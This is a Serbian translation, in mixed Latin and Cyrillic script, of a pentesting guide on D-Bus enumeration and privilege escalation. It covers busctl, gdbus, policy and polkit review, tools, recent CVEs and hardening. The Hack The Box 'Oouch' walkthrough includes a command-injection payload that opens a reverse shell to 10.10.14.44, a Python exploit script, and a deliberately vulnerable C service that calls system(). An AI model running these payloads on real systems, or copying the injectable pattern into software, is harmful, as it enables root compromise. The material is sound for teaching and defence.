# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>D-Bus enumeracija i eskalacija privilegija putem ubacivanja komandi

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-enumeration"></span>**Enumeracija putem grafičkog interfejsa**

D-Bus se koristi kao posrednik za međuprocesnu komunikaciju (IPC) u Ubuntu desktop okruženjima. Na Ubuntuu se istovremeno koristi nekoliko sabirnica poruka: sistemska sabirnica, koju uglavnom koriste **privilegovane usluge za izlaganje usluga važnih za ceo sistem**, i sesijska sabirnica za svakog prijavljenog korisnika, koja izlaže usluge važne samo za tog korisnika. Ovde se prvenstveno bavimo sistemskom sabirnicom zbog njene povezanosti sa uslugama koje rade sa višim privilegijama (npr. kao root), jer nam je cilj da eskaliramo privilegije. Treba napomenuti da arhitektura D-Bus-a koristi „ruter“ za svaku sesijsku sabirnicu, koji je odgovoran za preusmeravanje poruka klijenata odgovarajućim uslugama, na osnovu adrese koju klijenti navedu za uslugu sa kojom žele da komuniciraju.<sup>[[1]](#references)</sup>

Usluge na D-Bus-u definišu **objekti** i **interfejsi** koje izlažu. Objekti se mogu uporediti sa instancama klasa u standardnim OOP jezicima, pri čemu se svaka instanca jedinstveno identifikuje pomoću **putanje objekta**. Ova putanja, slično putanji u sistemu datoteka, jedinstveno identifikuje svaki objekat koji usluga izlaže. Za potrebe istraživanja ključan je interfejs **org.freedesktop.DBus.Introspectable** , koji sadrži samo jednu metodu, Introspect. Ova metoda vraća XML prikaz metoda, signala i svojstava koje objekat podržava; ovde ćemo se usredsrediti na metode, a svojstva i signale izostaviti.

Za komunikaciju sa D-Bus interfejsom korišćena su dva alata: CLI alat **gdbus** , za jednostavno pozivanje metoda koje D-Bus izlaže u skriptama, i [**D-Feet**](https://wiki.gnome.org/Apps/DFeet), grafički alat zasnovan na Python-u, namenjen enumeraciji usluga dostupnih na svakoj sabirnici i prikazu objekata sadržanih u svakoj usluzi.

```bash
sudo apt-get install d-feet
```

Ako proveravate **sesijsku sabirnicu**, prvo potvrdite trenutnu adresu:

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

Na prvoj slici prikazane su usluge registrovane na sistemskoj D-Bus sabirnici, a **org.debin.apt** je posebno istaknuta nakon izbora dugmeta System Bus. D-Feet upituje ovu uslugu za objekte i prikazuje interfejse, metode, svojstva i signale izabranih objekata, kao što se vidi na drugoj slici. Prikazan je i potpis svake metode.

Značajna funkcija je prikaz **identifikatora procesa (pid)** usluge i **komandne linije**, što je korisno za proveru da li usluga radi sa povišenim privilegijama, što je važno za istraživanje.

**D-Feet omogućava i pozivanje metoda**: korisnici mogu da unesu Python izraze kao parametre, koje D-Feet pretvara u D-Bus tipove pre nego što ih prosledi usluzi.

Međutim, imajte na umu da **neke metode zahtevaju autentifikaciju** pre nego što dozvole njihovo pozivanje. Zanemarićemo te metode, jer nam je cilj da eskaliramo privilegije bez akreditiva.

Takođe imajte na umu da neke usluge proveravaju kod druge D-Bus usluge pod nazivom org.freedeskto.PolicyKit1 da li korisniku treba dozvoliti određene radnje.

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**Enumeracija putem komandne linije**

### <span class="translation-source-anchor" id="list-service-objects"></span>Izlistavanje objekata usluge

Moguće je izlistati otvorene D-Bus interfejse pomoću:

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

Посебно су занимљиве услуге означене као **`(activatable)`** јер **још увек нису покренуте**, али захтев преко магистрале може да их покрене на захтев. Немојте се зауставити на `busctl list`; повежите те називе са стварним бинарним датотекама које би покренуле.

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

То вам брзо открива која ће се путања `Exec=` покренути за активирајући назив и под којим идентитетом. Ако је бинарна датотека или њен ланац извршавања слабо заштићен, неактивна услуга и даље може постати пут за ескалацију привилегија.

За привилеговану услугу за уписивање слика на USB уређаје, упоредите њен назив на системској магистрали са **ефективном** политиком за радњу уписивања слике. Застарело правило добављача може да додели административној Unix групи `ResultActive=yes` без захтева за лозинку; потврдите да је тренутни налог члан те групе, да је сесија активна, да је правило заиста учитано и да није замењено другим правилом, и да инсталирани помоћни програм и даље прихвата путање извора и одредишта које одабере позивалац. Сам опис услуге или стара верзија пакета не доказују да је могућ произвољан приступ датотекама. Ни одсуство описа за активирање не искључује могућност да је услуга већ покренута. Прегледајте фиксне датотеке политике и услуге без позивања методе за уписивање слике; погледајте [оригиналну анализу услуге](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/).

#### <span class="translation-source-anchor" id="connections"></span>Везе

[Са Википедије:](https://en.wikipedia.org/wiki/D-Bus) Када процес успостави везу са магистралом, магистрала тој вези додељује посебан назив магистрале који се назива _јединствени назив везе_. Називи магистрале овог типа су непроменљиви — загарантовано је да се неће променити док год веза постоји — и, што је још важније, не могу се поново користити током трајања магистрале. То значи да ниједна друга веза са том магистралом никада неће добити додељен такав јединствени назив везе, чак и ако исти процес затвори везу са магистралом и успостави нову. Јединствени називи веза лако се препознају јер почињу двотачком, иначе забрањеним знаком.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="service-object-info"></span>Информације о објекту услуге

Затим можете добити неке информације о интерфејсу помоћу:

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

Такође повежите назив магистрале са његовом `systemd` јединицом и путањом до извршне датотеке:

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

Ово даје одговор на важно оперативно питање током ескалације привилегија: **ако позив методе успе, која ће стварна бинарна датотека и јединица извршити радњу?**

### <span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>Навођење интерфејса објекта услуге

Морате имати довољне дозволе.

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>Интроспекција интерфејса објекта услуге

Обратите пажњу на то да је у овом примеру изабран најновији интерфејс откривен помоћу параметра `tree` (_погледајте претходни одељак_):

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

Обратите пажњу на методу `.Block` интерфејса `htb.oouch.Block` (она нас занима). „s“ у осталим колонама може да значи да се очекује стринг.

Пре него што покушате било шта опасно, најпре проверите методу **усмерену на читање** или на неки други начин ниског ризика. Тако се јасно разликују три случаја: погрешна синтакса, доступна метода чији је позив одбијен или доступна метода чији је позив дозвољен.

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>Повезивање метода D-Bus-а са политикама и радњама

Интроспекција вам говори **шта** можете да позовете, али вам не говори **зашто** је позив дозвољен или одбијен. За практичну процену могућности ескалације привилегија обично треба да прегледате **три слоја заједно**:

1. **Метаподаци о активацији** (датотеке `.service` или `SystemdService=`) да бисте сазнали који ће се бинарни програм и јединица заправо покренути.
2. **XML смернице за D-Bus** (`/etc/dbus-1/system.d/`, `/usr/share/dbus-1/system.d/`) да бисте сазнали ко сме да буде `own`, да `send_destination` или да `receive_sender`.
3. **Датотеке Polkit радњи** (`/usr/share/polkit-1/actions/*.policy`) да бисте сазнали подразумевани модел овлашћивања (`allow_active`, `allow_inactive`, `auth_admin`, `auth_self`, `org.freedesktop.policykit.imply`).

Korisne komande:

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

**Немојте** претпостављати да постоји пресликавање 1:1 између D-Bus методе и Polkit радње. Иста метода може да изабере различиту радњу у зависности од објекта који се мења или контекста извршавања. Зато практични поступак изгледа овако:

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose` и претражите релевантне датотеке `.policy`
3. безбедне пробе уживо помоћу `busctl call`, `gdbus call` или `dbusmap --enable-probes --null-agent`

Прокси и услуге за компатибилност захтевају додатну пажњу. **Прокси који ради као root** и прослеђује захтеве другој D-Bus услузи преко сопствене, унапред успостављене везе може ненамерно да наведе позадинску услугу да сваки захтев третира као да долази од UID-а 0, осим ако се идентитет првобитног позиваоца поново не провери.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="monitorcapture-interface"></span>Интерфејс за надгледање/снимање

Уз довољне привилегије (саме привилегије `send_destination` и `receive_sender` нису довољне) можете **надгледати D-Bus комуникацију**.

Да бисте **надгледали** **комуникацију** , морате бити **root.** Ако и даље наилазите на проблеме као root, погледајте [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) и [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)

> [!WARNING]
> Ако знате како да подесите D-Bus конфигурациону датотеку тако да **корисници који нису root могу да прислушкују** комуникацију, молим вас, **контактирајте ме**!

Различити начини надгледања:

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

У следећем примеру надгледа се интерфејс `htb.oouch.Block`, а **порука „**_**lalalalal**_**“ шаље се кроз miscommunication**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

Можете да користите `capture` уместо `monitor` да бисте сачували резултате у **pcapng** датотеку коју Wireshark може да отвори:

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="filtering-all-the-noise"></span>Филтрирање све буке <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

Ако на магистрали има превише информација, проследите правило за подударање, на пример:

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

Може се навести више правила. Ако се порука подудара са _било којим_ од правила, биће исписана. На пример:

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

За више информација о синтакси правила за подударање погледајте [документацију за D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html).<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="more"></span>Još

`busctl` има још више опција, [**све их пронађите овде**](https://www.freedesktop.org/software/systemd/man/busctl.html).

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**Ranljivi scenario**

Kao korisnik **qtc unutar hosta „oouch“ sa HTB-a** možete pronaći **neočekivanu konfiguracionu datoteku za D-Bus** koja se nalazi u _/etc/dbus-1/system.d/htb.oouch.Block.conf_:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

Iz prethodne konfiguracije imajte na umu da **morate biti korisnik `root` ili `www-data` da biste slali i primali informacije** putem ove D-BUS komunikacije.

Kao korisnik **qtc** unutar docker kontejnera **aeb4525789d8** možete pronaći kod povezan sa dbus-om u datoteci _/code/oouch/routes.py._ Ovo je zanimljivi deo koda:

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

Kao što vidite, kod se **povezuje sa D-Bus interfejsom** i prosleđuje „client_ip“ funkciji **„Block“** .

Sa druge strane D-Bus veze pokrenut je kompajlirani C binarni program. Ovaj kod **osluškuje** D-Bus vezu **tražeći IP adresu i poziva iptables preko funkcije `system`** da bi blokirao navedenu IP adresu.\
**Poziv funkcije `system` namerno je ranjiv na ubacivanje komandi**, pa će korisni teret poput sledećeg kreirati obrnutu ljusku: `;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-it"></span>Iskoristite ranjivost

Na kraju ove stranice možete pronaći **kompletan C kod D-Bus aplikacije**. U njemu, između redova 91–97, možete pronaći **način na koji su `D-Bus object path`** **i `interface name`** **registrovani**. Ove informacije će biti neophodne za slanje informacija D-Bus vezi:

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

Takođe, u redu 57 možete videti da se **jedina registrovana metoda** za ovu D-Bus komunikaciju zove `Block`(_**zato će u sledećem odeljku korisni tereti biti poslati servisnom objektu `htb.oouch.Block`, interfejsu `/htb/oouch/Block` i metodi `Block`**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

Sledeći Python kod će poslati korisni teret D-Bus vezi, metodi `Block`, putem `block_iface.Block(runme)` (_imajte na umu da je izdvojen iz prethodnog bloka koda_):

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl i dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send` je alat koji se koristi za slanje poruka „sabirnici poruka“.
- Sabirnica poruka – softver koji sistemi koriste kako bi omogućili jednostavnu komunikaciju između aplikacija. Povezana je sa redom poruka (poruke su poređane u nizu), ali se na sabirnici poruka poruke šalju po modelu pretplate, a slanje je veoma brzo.
- Oznaka „-system“ koristi se da naznači da je u pitanju sistemska poruka, a ne poruka sesije (što je podrazumevano).
- Oznaka „–print-reply“ koristi se za ispis poruke u odgovarajućem formatu i prijem svih odgovora u čoveku čitljivom obliku.
- „–dest=Dbus-Interface-Block“ je adresa Dbus interfejsa.
- „–string:“ označava tip poruke koju želimo da pošaljemo interfejsu. Postoji nekoliko formata za slanje poruka, kao što su double, bytes, booleans, int i objpath. Od ovoga je „putanja objekta” korisna kada želimo da pošaljemo putanju datoteke D-Bus interfejsu. U ovom slučaju možemo da upotrebimo posebnu datoteku (FIFO) kako bismo interfejsu prosledili komandu pod imenom datoteke. „string:;” – Ovo služi za ponovno pozivanje putanje objekta, gde postavljamo putanju/datoteku/komandu obrnute ljuske FIFO.

_Napomena: u `htb.oouch.Block.Block`, prvi deo (`htb.oouch.Block`) upućuje na servisni objekat, a poslednji deo (`.Block`) upućuje na naziv metode._

### <span class="translation-source-anchor" id="c-code"></span>C kod

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>Automatizovani alati za enumeraciju (2023–2025)

Ručno enumerisanje velike površine napada D-Bus-a pomoću `busctl`/`gdbus` brzo postaje naporno. Dva mala FOSS uslužna programa objavljena poslednjih godina mogu da ubrzaju rad tokom angažmana crvenog tima ili CTF takmičenja:

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap („Nmap za D-Bus”)
* Autor: @taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* Napisan u jeziku C; jedna statička binarna datoteka (<50 kB) koja prolazi kroz svaku putanju objekta, preuzima XML iz `Introspect` i mapira ga na PID/UID vlasnika.<sup>[[5]](#references)</sup>
* Korisne zastavice:
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* Alat označava nezaštićena dobro poznata imena znakom `!`, čime odmah otkriva servise koje možete *preuzeti* ili pozive metoda dostupne iz neprivilegovane ljuske.

### uptux.py
* Autor: @initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* Skripta napisana isključivo u Pythonu koja traži *upisive* putanje u systemd jedinicama **i** previše permisivnim datotekama D-Bus pravila (npr. `send_destination="*"`).<sup>[[6]](#references)</sup>
* Brza upotreba:
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* D-Bus modul pretražuje direktorijume navedene u nastavku i ističe servise koje običan korisnik može da lažira ili otme:
  * `/etc/dbus-1/system.d/` i `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/` (zamene dobavljača)

---

## <span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>Značajne D-Bus greške koje omogućavaju eskalaciju privilegija (2024–2025)

Praćenje nedavno objavljenih CVE-ova pomaže u uočavanju sličnih nebezbednih obrazaca u prilagođenom kodu. Dva dobra skorašnja primera su:<sup>[[2]](#references)[[3]](#references)</sup>

| Godina | CVE | Komponenta | Основни узрок | Pouka za ofanzivnu bezbednost |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | Услуга која је радила са привилегијама root-а излагала је D-Bus интерфејс који су непривилеговани корисници могли поново да конфигуришу, укључујући и учитавање понашања макроа под контролом нападача. | Ако демон излаже **управљање уређајима/профилима/конфигурацијом** преко системске магистрале, третирајте конфигурацију која може да се мења и функције макроа као примитиве за извршавање кода, а не само као „подешавања“. |
| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | Прокси за компатибилност који је радио са привилегијама root-а прослеђивао је захтеве позадинским услугама не чувајући безбедносни контекст првобитног позиваоца, па су позадинске услуге веровале проксију као кориснику са UID-ом 0. | Третирајте D-Bus услуге **проксија / моста / за компатибилност** као посебну класу грешака: ако прослеђују привилеговане позиве, проверите како се UID позиваоца и Polkit контекст преносе до позадинске услуге. |

Обратите пажњу на следеће обрасце:
1. Услуга ради **са привилегијама root-а на системској магистрали**.
2. Или **нема провере овлашћења**, или се провера врши над **погрешним субјектом**.
3. Доступни метод на крају мења стање система: инсталирање пакета, измене корисника/група, конфигурација покретачког програма, ажурирање профила уређаја, уписивање датотека или директно извршавање команди.

Користите `dbusmap --enable-probes` или ручно покрените `busctl call` да бисте потврдили да ли је метод доступан, а затим прегледајте XML смернице услуге и Polkit радње да бисте утврдили **који субјекат** заправо подлеже провери овлашћења.

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>Брзе мере за ојачавање безбедности и откривање

* Потражите смернице које дозвољавају писање свим корисницима или имају отворене дозволе за *слање/пријем*:
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* Захтевајте Polkit за опасне методе – чак и проксији који раде као *root* треба да проследе PID *позиваоца* функцији `polkit_authority_check_authorization_sync()`, уместо сопственог PID-а.
* Укините привилегије дуготрајним помоћним процесима (користите `sd_pid_get_owner_uid()` да бисте променили просторе имена након повезивања са магистралом).
* Ако не можете да уклоните услугу, бар је *ограничите* на наменску Unix групу и ограничите приступ у њеној XML смерници.
* Плави тим: снимите системску магистралу помоћу `busctl capture > /var/log/dbus_$(date +%F).pcapng` и увезите снимак у Wireshark ради откривања аномалија.

---

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Ескалација привилегија у USBCreator-у преко D-Bus-а у Ubuntu Desktop-у](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752: D-Bus услуга дозвољава конфигурисање било ком непривилегованом кориснику](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy: заобилажење аутентификације у Deepin D-Bus прокси услузи (CVE-2025-23222)](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus – Википедија](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap – „Nmap за D-Bus“](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - D-Bus документација](http://dbus.freedesktop.org/doc/dbus-specification.html)

